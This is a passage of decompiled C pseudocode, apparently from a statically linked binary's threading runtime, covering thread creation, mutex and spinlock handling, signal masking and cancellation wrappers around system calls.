      puVar3[0x51] = 1;
    }
    FUN_0040e91f(puVar1);
    goto switchD_0040d18c_default;
  case 2:
    DAT_0052d2f0 = 1;
    DAT_0052d2f4 = local_168;
    for (puVar18 = (undefined8 *)*local_178; puVar18 != puVar16; puVar18 = (undefined8 *)*puVar18) {
      FUN_004110b0(*(undefined4 *)(puVar18 + 5),DAT_00528770);
    }
    for (puVar16 = (undefined8 *)*puVar18; puVar16 != puVar18; puVar16 = (undefined8 *)*puVar16) {
      FUN_0040ed8f(*(undefined4 *)(puVar16 + 5),0,0x80000000);
    }
    thunk_FUN_0040f486(puVar16);
LAB_0040d6ca:
    FUN_00410ea8(0);
  case 3:
    DAT_00529034 = 1;
    FUN_0040cf49();
    puVar16 = *(undefined8 **)PTR_LOOP_00528760;
    if (*(undefined8 **)PTR_LOOP_00528760 != (undefined8 *)PTR_LOOP_00528760)
    goto switchD_0040d18c_default;
    goto LAB_0040d6f3;
  case 4:
    FUN_0040dd84(CONCAT44(uStack_164,local_168));
    goto switchD_0040d18c_default;
  case 5:
    if ((DAT_0053b9f0 != 0) && (0 < DAT_00528774)) {
      FUN_0040e241();
    }
  default:
    goto switchD_0040d18c_default;
  }
  puVar13 = (undefined4 *)CONCAT44(uStack_164,local_168);
  iVar5 = *(int *)((long)local_178 + 0x2a4);
  uVar2 = *(undefined4 *)(local_178 + 5);
  iVar6 = FUN_00410ffc();
  if ((puVar13 == (undefined4 *)0x0) || (puVar13[1] == 0)) {
LAB_0040d1ee:
    for (local_198 = 2; local_198 < 0x400; local_198 = local_198 + 1) {
      if ((&PTR_LOOP_00520150)[local_198 * 4] == (undefined *)0x0) {
        if ((puVar13 != (undefined4 *)0x0) && (puVar13[8] != 0)) {
          lVar20 = *(ulong *)(puVar13 + 10) - *(long *)(puVar13 + 0xc);
          DAT_0053b9d8 = 1;
          plVar17 = (long *)((*(ulong *)(puVar13 + 10) & 0xfffffffffffffff8) - 0x300);
          goto LAB_0040d31d;
        }
        uVar19 = (ulong)(0x200000 - iVar6);
        if ((puVar13 == (undefined4 *)0x0) ||
           (uVar14 = ((ulong)((long)(iVar6 + -1) + *(long *)(puVar13 + 0xc)) / (ulong)(long)iVar6) *
                     (long)iVar6, uVar19 < uVar14)) {
          uVar14 = uVar19;
        }
        plVar17 = (long *)((DAT_0052d2d8 - ((int)local_198 << 0x15)) + 0x1ffd00);
        lVar20 = FUN_00410d90((long)plVar17 + DAT_0052f3c8 * -4 + 0x300,DAT_0052f3c8 * 4,7,0x132,
                              0xffffffff,0);
        if (lVar20 == -1) goto LAB_0040d325;
        lVar20 = (long)plVar17 + (0x300 - uVar14);
        if (uVar14 == uVar19) {
LAB_0040d31d:
          lVar21 = 0;
          lVar15 = 0;
        }
        else {
          lVar15 = *(long *)(puVar13 + 6);
          lVar21 = lVar20 - lVar15;
          lVar12 = FUN_00410d90(lVar21,lVar15,0,0x10,0xffffffff,0);
          if (lVar12 == -1) goto LAB_0040d31d;
        }
        FUN_00412ec0(plVar17,0,0x300);
        DAT_00528140 = DAT_00528140 + 1;
        DAT_00529038 = DAT_00529038 + 0x400;
        lVar12 = DAT_00529038 + local_198;
        plVar17[4] = lVar12;
        *(undefined1 *)(plVar17 + 0xf) = 0;
        plVar17[0x10] = (long)(plVar17 + 0x11);
        *(undefined1 *)((long)plVar17 + 0x79) = 0;
        plVar17[0x51] = lVar21;
        plVar17[0x52] = lVar15;
        lVar15 = local_198 * 0x20;
        plVar17[0x12] = (long)(plVar17 + 0x13);
        plVar17[0x53] = (long)plVar17;
        plVar17[6] = (long)(&DAT_00520140 + lVar15);
        *(int *)(plVar17 + 0x54) = (int)local_198;
        *(undefined8 *)(&DAT_00520140 + lVar15) = 0;
        *(undefined4 *)(lVar15 + 0x520148) = 0;
        (&PTR_LOOP_00520150)[local_198 * 4] = (undefined *)plVar17;
        *(long *)(&DAT_00520158 + lVar15) = lVar20;
        *(undefined4 *)(plVar17 + 0x28) = 0xffffffff;
        if (puVar13 != (undefined4 *)0x0) {
          *(char *)((long)plVar17 + 0x51) = (char)*puVar13;
          *(undefined4 *)(plVar17 + 0x50) = puVar13[8];
          if (puVar13[3] == 0) {
            uVar8 = FUN_00411574(uVar2);
            *(undefined4 *)(plVar17 + 0x28) = uVar8;
            FUN_00411548(uVar2,(long)plVar17 + 0x144);
          }
          else if (puVar13[3] == 1) {
            *(undefined4 *)(plVar17 + 0x28) = puVar13[1];
            FUN_00412e50((long)plVar17 + 0x144,puVar13 + 2,4);
          }
          *(undefined4 *)((long)plVar17 + 0x2c) = *(undefined4 *)((long)plVar17 + 0x144);
        }
        plVar17[0x16] = lVar10;
        plVar17[0x17] = lVar4;
        FUN_00412e50(plVar17 + 0x18,local_150,0x80);
        FUN_0040ccac(*(undefined4 *)((long)plVar17 + 0x2c));
        plVar17[1] = (long)PTR_LOOP_00528760;
        *plVar17 = *(long *)PTR_LOOP_00528760;
        *(long **)(*(long *)PTR_LOOP_00528760 + 8) = plVar17;
        *(long **)PTR_LOOP_00528760 = plVar17;
        if ((iVar5 == 0) || (-1 < (char)(*(byte *)(puVar16 + 0x55) | (byte)DAT_0053b9dc))) {
LAB_0040d53a:
          iVar5 = FUN_00410df0(FUN_0040cd97,plVar17,DAT_00528770 | 0xf00,plVar17);
        }
        else {
          FUN_0040e875(plVar17[6],0);
          iVar5 = FUN_00410df0(0x40ce5a,plVar17,DAT_00528770 | 0xf00,plVar17);
          if (iVar5 != -1) {
            plVar17[0x57] = (long)plVar17;
            *(undefined4 *)(plVar17 + 0x56) = 8;
            _DAT_0053b9e8 = plVar17;
            *(int *)(plVar17 + 5) = iVar5;
            FUN_0041067c();
            FUN_0040e91f(plVar17[6]);
          }
          if (iVar5 == 0) goto LAB_0040d53a;
        }
        if (iVar5 == -1) {
          lVar10 = *plVar17;
          *(long *)(lVar10 + 8) = plVar17[1];
          *(long *)plVar17[1] = lVar10;
          if ((puVar13 == (undefined4 *)0x0) || (puVar13[8] == 0)) {
            if (plVar17[0x52] != 0) {
              FUN_00411178(plVar17[0x51]);
            }
            FUN_00411178((long)plVar17 + DAT_0052f3c8 * -4 + 0x300);
          }
          (&PTR_LOOP_00520150)[local_198 * 4] = (undefined *)0x0;
          *(undefined8 *)(&DAT_00520158 + local_198 * 0x20) = 0;
          DAT_00528140 = DAT_00528140 + -1;
          puVar13 = (undefined4 *)FUN_0040c803();
          uVar8 = *puVar13;
        }
        else {
          *(int *)(plVar17 + 5) = iVar5;
          puVar16[0xb] = lVar12;
          uVar8 = 0;
        }
        goto LAB_0040d601;
      }
LAB_0040d325:
    }
    uVar8 = 0xb;
  }
  else {
    iVar7 = FUN_00410fd4();
    uVar8 = 1;
    if (iVar7 == 0) goto LAB_0040d1ee;
  }
LAB_0040d601:
  *(undefined4 *)(puVar16 + 0xc) = uVar8;
  puVar16 = local_178;
LAB_0040d6f3:
  thunk_FUN_0040f486(puVar16);
  goto switchD_0040d18c_default;
}



void FUN_0040d732(long *param_1,undefined8 param_2,undefined8 param_3,int param_4)

{
  long *extraout_RDX;
  long lVar1;
  
  lVar1 = 0;
  FUN_0040e875(PTR_DAT_00528490);
  FUN_0040e91f(PTR_DAT_00528490);
  FUN_0040d048();
  if (lVar1 != 0) {
    if (param_4 != 0) {
      for (; *param_1 != 0; param_1 = (long *)(*param_1 + 8)) {
      }
    }
    *extraout_RDX = lVar1;
    extraout_RDX[1] = *param_1;
    *param_1 = (long)extraout_RDX;
  }
  return;
}



void FUN_0040d77d(undefined8 *param_1)

{
  for (; param_1 != (undefined8 *)0x0; param_1 = (undefined8 *)param_1[1]) {
    (*(code *)*param_1)();
  }
  return;
}



int FUN_0040d790(void)

{
  undefined8 uVar1;
  int iVar2;
  undefined8 uVar3;
  undefined1 auStack_38 [24];
  
  FUN_00410a11(&DAT_00529040);
  uVar3 = DAT_00529078;
  uVar1 = DAT_00529070;
  FUN_0040d77d(DAT_00529068);
  FUN_00410aaa();
  FUN_00410a11(&DAT_00528b60);
  iVar2 = FUN_00410f80();
  if (iVar2 == 0) {
    FUN_0041076b(auStack_38);
    FUN_00410777(auStack_38,1);
    FUN_0041070e(&DAT_00528b60,auStack_38);
    FUN_00410774(auStack_38);
    FUN_0041076b(auStack_38);
    FUN_00410777(auStack_38,0);
    FUN_0041070e(&DAT_00529040,auStack_38);
    FUN_00410774(auStack_38);
    FUN_0040f577();
    FUN_00410680();
    FUN_004107a8();
    uVar3 = uVar1;
  }
  else {
    FUN_0041082d(&DAT_00528b60);
    FUN_0041082d(&DAT_00529040);
    FUN_004108ac();
  }
  FUN_0040d77d(uVar3);
  return iVar2;
}



undefined ** FUN_0040da79(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined8 FUN_0040dd84(long param_1)

{
  int iVar1;
  long lVar2;
  undefined4 *puVar3;
  int *piVar4;
  undefined1 auStack_c8 [8];
  undefined4 local_c0;
  long local_b8;
  
  lVar2 = FUN_0040da79();
  if (*(long *)(lVar2 + 0xa0) == 0) {
    FUN_0040e875(param_1);
    if (*(long *)(param_1 + 0x18) == 0) {
      if (*(int *)(param_1 + 0x10) == 0x7fffffff) {
        puVar3 = (undefined4 *)FUN_0040c803();
        *puVar3 = 0x22;
        FUN_0040e91f(param_1);
        return 0xffffffff;
      }
      *(int *)(param_1 + 0x10) = *(int *)(param_1 + 0x10) + 1;
      FUN_0040e91f(param_1);
    }
    else {
      lVar2 = *(long *)(param_1 + 0x18);
      if (lVar2 != 0) {
        *(undefined8 *)(param_1 + 0x18) = *(undefined8 *)(lVar2 + 0x10);
        *(undefined8 *)(lVar2 + 0x10) = 0;
      }
      FUN_0040e91f(param_1);
      *(undefined1 *)(lVar2 + 0x2d2) = 1;
      FUN_0040f486(lVar2);
    }
  }
  else {
    if ((DAT_00528768 < 0) && (iVar1 = FUN_0040f818(), iVar1 < 0)) {
      puVar3 = (undefined4 *)FUN_0040c803();
      *puVar3 = 0xb;
      return 0xffffffff;
    }
    local_c0 = 4;
    local_b8 = param_1;
    do {
      lVar2 = FUN_00411790(DAT_00528768,auStack_c8,0xa8);
      if (lVar2 != -1) {
        return 0;
      }
      piVar4 = (int *)FUN_0040c803();
    } while (*piVar4 == 4);
  }
  return 0;
}



undefined ** FUN_0040de75(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined8 FUN_0040df90(int param_1,ulong *param_2,undefined8 *param_3)

{
  undefined8 uVar1;
  undefined1 **ppuVar2;
  undefined1 *local_c8 [21];
  
  if (((param_1 == DAT_0052876c) || (param_1 == DAT_00528770)) ||
     ((param_1 == DAT_00528774 && (0 < param_1)))) {
    uVar1 = 0x16;
  }
  else {
    ppuVar2 = (undefined1 **)(undefined1 *)0x0;
    if (((param_2 != (ulong *)0x0) &&
        (FUN_00412e50(local_c8,param_2,0x98), ppuVar2 = local_c8, 0 < param_1 && 1 < *param_2)) &&
       (ppuVar2 = local_c8, param_1 < 0x41)) {
      if ((param_2[0x11] & 4) == 0) {
        local_c8[0] = &LAB_0040df25;
        ppuVar2 = local_c8;
      }
      else {
        local_c8[0] = &LAB_0040deba;
        ppuVar2 = local_c8;
      }
    }
    uVar1 = FUN_00410c99(param_1,ppuVar2,param_3);
    if ((int)uVar1 != -1) {
      if (param_1 - 1U < 0x40) {
        if (param_3 != (undefined8 *)0x0) {
          *param_3 = *(undefined8 *)(&DAT_00529080 + (long)param_1 * 8);
        }
        if (param_2 != (ulong *)0x0) {
          *(ulong *)(&DAT_00529080 + (long)param_1 * 8) = *param_2;
        }
      }
      uVar1 = 0;
    }
  }
  return uVar1;
}



undefined8 FUN_0040e070(undefined8 param_1,undefined4 *param_2)

{
  int iVar1;
  int iVar2;
  undefined1 local_218 [208];
  undefined *local_148;
  undefined1 local_140 [128];
  undefined4 local_c0;
  undefined1 local_a8 [136];
  long local_20;
  
  local_20 = FUN_0040de75();
  FUN_00413938(local_a8);
  FUN_00413900(local_a8,DAT_00528770);
  for (iVar2 = 1; iVar2 < 0x42; iVar2 = iVar2 + 1) {
    iVar1 = FUN_00413950(param_1,iVar2);
    if ((((iVar1 != 0) && (iVar2 != DAT_0052876c)) && (iVar2 != DAT_00528770)) &&
       (iVar2 != DAT_00528774)) {
      FUN_00413900(local_a8,iVar2);
      if (*(ulong *)(&DAT_00529080 + (long)iVar2 * 8) < 2) {
        local_148 = &DAT_0040de74;
        FUN_00413924(local_140);
        local_c0 = 0;
        FUN_0040df90(iVar2,&local_148,0);
      }
    }
  }
  iVar2 = FUN_00410dc0(local_218,1);
  if (iVar2 == 0) {
    *(undefined1 **)(local_20 + 0x48) = local_218;
    if ((*(char *)(local_20 + 0x7a) == '\0') || (*(char *)(local_20 + 0x78) != '\0')) {
      *(undefined4 *)(local_20 + 0x38) = 0;
      *(undefined1 *)(local_20 + 0xa8) = 1;
      FUN_004116f4(local_a8);
    }
  }
  *(undefined8 *)(local_20 + 0x48) = 0;
  FUN_0040ffd3();
  *param_2 = *(undefined4 *)(local_20 + 0x38);
  return 0;
}



undefined4 FUN_0040e1d3(long param_1,undefined4 param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  ulong uVar4;
  undefined4 *puVar5;
  undefined4 uVar6;
  
  uVar4 = (ulong)((uint)param_1 & 0x3ff);
  puVar1 = &DAT_00520140 + uVar4 * 0x20;
  FUN_0040e875(puVar1,0);
  puVar2 = (&PTR_LOOP_00520150)[uVar4 * 4];
  if ((puVar2 == (undefined *)0x0) || (*(long *)(puVar2 + 0x20) != param_1)) {
    FUN_0040e91f(puVar1);
    uVar6 = 3;
  }
  else {
    uVar6 = *(undefined4 *)(puVar2 + 0x28);
    FUN_0040e91f(puVar1);
    iVar3 = FUN_004110b0(uVar6,param_2);
    uVar6 = 0;
    if (iVar3 == -1) {
      puVar5 = (undefined4 *)FUN_0040c803();
      uVar6 = *puVar5;
    }
  }
  return uVar6;
}



undefined8 FUN_0040e241(undefined4 param_1)

{
  int iVar1;
  undefined8 uVar2;
  int *piVar3;
  
  uVar2 = FUN_0040f349();
  iVar1 = FUN_0040e1d3(uVar2,param_1);
  uVar2 = 0;
  if (iVar1 != 0) {
    piVar3 = (int *)FUN_0040c803();
    *piVar3 = iVar1;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}



undefined4 FUN_0040e267(int param_1,long param_2,undefined8 param_3)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  undefined1 *puVar4;
  undefined1 auStack_98 [128];
  
  puVar4 = (undefined1 *)0x0;
  if (param_2 != 0) {
    FUN_00412e50(auStack_98,param_2,0x80);
    iVar1 = DAT_0052876c;
    if (param_1 != 1) {
      if (param_1 == 2) {
        FUN_004138dc(auStack_98,DAT_0052876c);
      }
      else {
        puVar4 = auStack_98;
        if (param_1 != 0) goto LAB_0040e2cf;
      }
      FUN_00413900(auStack_98,DAT_00528770);
      puVar4 = auStack_98;
      iVar1 = DAT_00528774;
      if (DAT_00528774 < 1) goto LAB_0040e2cf;
    }
    FUN_00413900(auStack_98,iVar1);
    puVar4 = auStack_98;
  }
LAB_0040e2cf:
  iVar1 = FUN_0041169c(param_1,puVar4,param_3);
  uVar3 = 0;
  if (iVar1 == -1) {
    puVar2 = (undefined4 *)FUN_0040c803();
    uVar3 = *puVar2;
  }
  return uVar3;
}



undefined ** FUN_0040e2f4(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined8 FUN_0040e34e(int param_1)

{
  long lVar1;
  
  lVar1 = FUN_0040e2f4();
  return *(undefined8 *)(lVar1 + 0x248 + (long)param_1 * 8);
}



undefined1  [16] FUN_0040e363(int param_1,undefined8 param_2)

{
  undefined1 auVar1 [16];
  long lVar2;
  undefined8 uStack_18;
  
  lVar2 = FUN_0040e2f4();
  *(undefined8 *)(lVar2 + 0x248 + (long)param_1 * 8) = param_2;
  auVar1._8_8_ = 0;
  auVar1._0_8_ = uStack_18;
  return auVar1 << 0x40;
}



void FUN_0040e3c9(void)

{
  code *pcVar1;
  long lVar2;
  long *plVar3;
  int iVar4;
  byte bVar5;
  int iVar6;
  int iVar7;
  
  lVar2 = FUN_0040e2f4();
  bVar5 = 1;
  for (iVar7 = 0; (bool)(bVar5 & iVar7 < 4); iVar7 = iVar7 + 1) {
    bVar5 = 0;
    for (iVar4 = 0; iVar4 < 0x20; iVar4 = iVar4 + 1) {
      iVar6 = 0;
      if (*(long *)(lVar2 + 0x148 + (long)iVar4 * 8) != 0) {
        for (; iVar6 < 0x20; iVar6 = iVar6 + 1) {
          pcVar1 = *(code **)(&DAT_005292a8 + (long)(iVar4 * 0x20 + iVar6) * 0x10);
          plVar3 = (long *)((long)iVar6 * 8 + *(long *)(lVar2 + 0x148 + (long)iVar4 * 8));
          if (*plVar3 != 0 && pcVar1 != (code *)0x0) {
            *plVar3 = 0;
            (*pcVar1)();
            bVar5 = 1;
          }
        }
      }
    }
  }
  FUN_0040e875(*(undefined8 *)(lVar2 + 0x30),lVar2);
  for (iVar7 = 0; iVar7 < 0x20; iVar7 = iVar7 + 1) {
    if (*(long *)(lVar2 + 0x148 + (long)iVar7 * 8) != 0) {
      FUN_00414693();
      *(undefined8 *)(lVar2 + 0x148 + (long)iVar7 * 8) = 0;
    }
  }
  FUN_0040e91f(*(undefined8 *)(lVar2 + 0x30));
  return;
}



long * FUN_0040e64c(long *param_1,long *param_2,long *param_3)

{
  long *plVar1;
  long *plVar2;
  bool bVar3;
  
  if (param_2 == param_1) {
    LOCK();
    plVar2 = (long *)*param_2;
    bVar3 = param_3 == plVar2;
    if (bVar3) {
      *param_2 = *param_3;
      plVar2 = param_3;
    }
    UNLOCK();
    plVar1 = param_2;
    if (bVar3) {
      return plVar2;
    }
    do {
      param_2 = plVar1;
      plVar1 = (long *)*param_2;
    } while (param_3 != (long *)*param_2);
  }
  param_3 = (long *)*param_3;
  *param_2 = (long)param_3;
  return param_3;
}



void FUN_0040e676(int *param_1)

{
  int iVar1;
  int iVar2;
  undefined8 local_28;
  undefined8 local_20;
  
  do {
    iVar2 = 0;
    while( true ) {
      LOCK();
      iVar1 = *param_1;
      *param_1 = 1;
      UNLOCK();
      if (iVar1 == 0) {
        return;
      }
      if (0x31 < iVar2) break;
      iVar2 = iVar2 + 1;
      FUN_004115cc();
    }
    local_28 = 0;
    local_20 = 0x1e8481;
    FUN_0040f0b6(&local_28,0);
  } while( true );
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_0040e6bf(undefined8 *param_1)

{
  FUN_0040e676(&DAT_0052d2d0);
  *param_1 = DAT_0052d2c8;
  DAT_0052d2c8 = param_1;
  _DAT_0052d2d0 = 0;
  return;
}



void thunk_FUN_0040f486(long param_1)

{
  FUN_004110b0(*(undefined4 *)(param_1 + 0x28),DAT_0052876c);
  return;
}



undefined8 FUN_0040e6ef(undefined8 *param_1)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  undefined8 *puVar5;
  int iVar6;
  undefined8 *puVar7;
  undefined8 uStack_38;
  
  do {
    while (puVar4 = (undefined8 *)*param_1, (undefined8 *)0x1 < puVar4) {
      iVar6 = -0x80000000;
      puVar1 = puVar4;
      puVar5 = param_1;
      puVar7 = param_1;
      while (puVar3 = puVar1, puVar3 != (undefined8 *)0x1) {
        if (*(int *)(puVar3 + 2) == 0) {
          if (iVar6 <= *(int *)(puVar3[1] + 0x2c)) {
            puVar4 = puVar3;
            puVar7 = puVar5;
            iVar6 = *(int *)(puVar3[1] + 0x2c);
          }
          puVar1 = (undefined8 *)*puVar3;
          puVar5 = puVar3;
        }
        else {
          FUN_0040e64c(param_1,puVar5,puVar3);
          FUN_0040e6bf(puVar3);
          puVar1 = (undefined8 *)*puVar5;
        }
      }
      if (iVar6 != -0x80000000) {
        LOCK();
        iVar6 = *(int *)(puVar4 + 2);
        *(int *)(puVar4 + 2) = 1;
        UNLOCK();
        if (iVar6 == 0) {
          FUN_0040e64c(param_1,puVar7,puVar4);
          uVar2 = thunk_FUN_0040f486(puVar4[1]);
          return uVar2;
        }
      }
    }
    LOCK();
    puVar1 = (undefined8 *)*param_1;
    if (puVar4 == puVar1) {
      *param_1 = 0;
    }
    UNLOCK();
  } while (puVar4 != puVar1);
  return uStack_38;
}



undefined ** FUN_0040e7cc(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



void thunk_FUN_0040f494(long param_1)

{
  undefined1 auStack_98 [136];
  
  FUN_0041169c(2,0,auStack_98);
  FUN_00413900(auStack_98,DAT_0052876c);
  *(undefined4 *)(param_1 + 0x38) = 0;
  do {
    FUN_004116f4(auStack_98);
  } while (*(int *)(param_1 + 0x38) != DAT_0052876c);
  return;
}



long FUN_0040e816(long *param_1,long param_2)

{
  long lVar1;
  long lVar2;
  long *plVar3;
  bool bVar4;
  long local_38;
  long local_30;
  undefined4 local_28;
  
  do {
    lVar1 = *param_1;
    plVar3 = (long *)0x1;
    if (lVar1 != 0) {
      if (param_2 == 0) {
        param_2 = FUN_0040e7cc();
      }
      plVar3 = &local_38;
      local_30 = param_2;
    }
    local_28 = 0;
    LOCK();
    lVar2 = *param_1;
    bVar4 = lVar1 == lVar2;
    if (bVar4) {
      *param_1 = (long)plVar3;
      lVar2 = lVar1;
    }
    UNLOCK();
    local_38 = lVar1;
  } while (!bVar4);
  if (lVar1 != 0) {
    lVar2 = thunk_FUN_0040f494();
  }
  return lVar2;
}



ulong FUN_0040e875(ulong *param_1,ulong param_2)

{
  ulong uVar1;
  ulong uVar2;
  ulong uVar3;
  int iVar4;
  bool bVar5;
  bool bVar6;
  
  if (*param_1 == 0) {
    LOCK();
    uVar2 = *param_1;
    bVar5 = uVar2 == 0;
    if (bVar5) {
      *param_1 = 1;
      uVar2 = 0;
    }
    UNLOCK();
    if (bVar5) {
      return uVar2;
    }
  }
  iVar4 = 0;
  while( true ) {
    do {
      uVar2 = *param_1;
      if ((uVar2 & 1) == 0) {
        bVar5 = true;
        uVar1 = uVar2;
      }
      else {
        if (param_2 == 0) {
          param_2 = FUN_0040e7cc();
        }
        bVar5 = false;
        uVar1 = param_2;
      }
      if (param_2 != 0) {
        *(ulong *)(param_2 + 0x18) = uVar2;
      }
      LOCK();
      uVar3 = *param_1;
      bVar6 = uVar2 == uVar3;
      if (bVar6) {
        *param_1 = uVar1 | 1;
        uVar3 = uVar2;
      }
      UNLOCK();
    } while (!bVar6);
    if (bVar5) break;
    while (thunk_FUN_0040f494(param_2), *(long *)(param_2 + 0x18) != 0) {
      iVar4 = iVar4 + 1;
    }
  }
  while (iVar4 = iVar4 + -1, iVar4 != -1) {
    uVar3 = thunk_FUN_0040f486(param_2);
  }
  return uVar3;
}



undefined8 FUN_0040e91f(ulong *param_1)

{
  ulong uVar1;
  ulong uVar2;
  ulong *puVar3;
  ulong uVar4;
  ulong *puVar5;
  int iVar6;
  
  while( true ) {
    while (uVar1 = *param_1, uVar1 == 1) {
      LOCK();
      uVar1 = *param_1;
      if (uVar1 == 1) {
        *param_1 = 0;
      }
      UNLOCK();
      if (uVar1 == 1) {
        return 0;
      }
    }
    iVar6 = 0;
    uVar4 = uVar1 & 0xfffffffffffffffe;
    puVar3 = param_1;
    puVar5 = param_1;
    for (uVar2 = uVar4; uVar2 != 0; uVar2 = *(ulong *)(uVar2 + 0x18) & 0xfffffffffffffffe) {
      if (iVar6 <= *(int *)(uVar2 + 0x2c)) {
        puVar3 = puVar5;
        iVar6 = *(int *)(uVar2 + 0x2c);
      }
      puVar5 = (ulong *)(uVar2 + 0x18);
    }
    if (puVar3 != param_1) break;
    LOCK();
    uVar2 = *param_1;
    if (uVar1 == uVar2) {
      *param_1 = *(ulong *)(uVar4 + 0x18) & 0xfffffffffffffffe;
    }
    UNLOCK();
    if (uVar1 == uVar2) goto LAB_0040e9b9;
  }
  uVar4 = *puVar3 & 0xfffffffffffffffe;
  *puVar3 = *(ulong *)(uVar4 + 0x18);
  do {
    uVar2 = *param_1;
    LOCK();
    uVar1 = *param_1;
    if (uVar2 == uVar1) {
      *param_1 = uVar2 & 0xfffffffffffffffe;
    }
    UNLOCK();
  } while (uVar2 != uVar1);
LAB_0040e9b9:
  *(undefined8 *)(uVar4 + 0x18) = 0;
  thunk_FUN_0040f486(uVar4);
  return 0;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

undefined8 FUN_0040e9d0(long *param_1,long param_2,undefined8 param_3)

{
  long lVar1;
  long lVar2;
  long *plVar3;
  undefined8 uVar4;
  long *plVar5;
  
  FUN_0040e676(&DAT_0052d2d0);
  plVar3 = (long *)0x0;
  if (DAT_0052d2c8 != (long *)0x0) {
    plVar3 = DAT_0052d2c8;
    DAT_0052d2c8 = (long *)*DAT_0052d2c8;
  }
  _DAT_0052d2d0 = 0;
  if ((plVar3 == (long *)0x0) && (plVar3 = (long *)FUN_00413b00(0x18), plVar3 == (long *)0x0)) {
    FUN_0040e816(param_1,param_2);
  }
  else {
    do {
      lVar2 = *param_1;
      plVar5 = (long *)0x1;
      if (lVar2 != 0) {
        if (param_2 == 0) {
          param_2 = FUN_0040e7cc();
        }
        plVar3[1] = param_2;
        plVar5 = plVar3;
      }
      *(undefined4 *)(plVar3 + 2) = 0;
      *plVar3 = lVar2;
      LOCK();
      lVar1 = *param_1;
      if (lVar2 == lVar1) {
        *param_1 = (long)plVar5;
      }
      UNLOCK();
    } while (lVar2 != lVar1);
    if ((lVar2 != 0) && (uVar4 = FUN_0040f364(param_2,param_3), (int)uVar4 == 0)) {
      LOCK();
      lVar2 = plVar3[2];
      *(int *)(plVar3 + 2) = (int)CONCAT71((int7)((ulong)uVar4 >> 8),1);
      UNLOCK();
      if (CONCAT44((int)((ulong)uVar4 >> 0x20),(int)lVar2) == 0) {
        return 0;
      }
      thunk_FUN_0040f494(param_2);
    }
    FUN_0040e6bf(plVar3);
  }
  return 1;
}



undefined8
FUN_0040eac0(undefined4 param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4,
            undefined8 param_5,undefined4 param_6)

{
  undefined8 uVar1;
  undefined4 local_34;
  
  FUN_0040fff6(1,&local_34);
  uVar1 = FUN_00413824(param_1,param_2,param_3,param_4,param_5,param_6);
  FUN_0040fff6(local_34,0);
  return uVar1;
}



undefined8 FUN_0040eb6a(undefined4 param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4)

{
  undefined8 uVar1;
  undefined4 local_24;
  
  FUN_0040fff6(1,&local_24);
  uVar1 = FUN_004137e8(param_1,param_2,param_3,param_4);
  FUN_0040fff6(local_24,0);
  return uVar1;
}



undefined8
FUN_0040ec02(undefined4 param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4,
            undefined8 param_5,undefined8 param_6)

{
  undefined8 uVar1;
  undefined4 local_34;
  
  FUN_0040fff6(1,&local_34);
  uVar1 = FUN_00413788(param_1,param_2,param_3,param_4,param_5,param_6);
  FUN_0040fff6(local_34,0);
  return uVar1;
}



undefined8 FUN_0040ec66(undefined4 param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4)

{
  undefined8 uVar1;
  undefined4 local_24;
  
  FUN_0040fff6(1,&local_24);
  uVar1 = FUN_0041377c(param_1,param_2,param_3,param_4);
  FUN_0040fff6(local_24,0);
  return uVar1;
}



undefined4 FUN_0040ecb8(undefined4 param_1,undefined8 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_1c;
  
  FUN_0040fff6(1,&local_1c);
  uVar1 = FUN_004136f0(param_1,param_2,param_3);
  FUN_0040fff6(local_1c,0);
  return uVar1;
}



undefined4 FUN_0040ed8f(undefined4 param_1,undefined8 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_1c;
  
  FUN_0040fff6(1,&local_1c);
  uVar1 = FUN_00411788(param_1,param_2,param_3);
  FUN_0040fff6(local_1c,0);
  return uVar1;
}



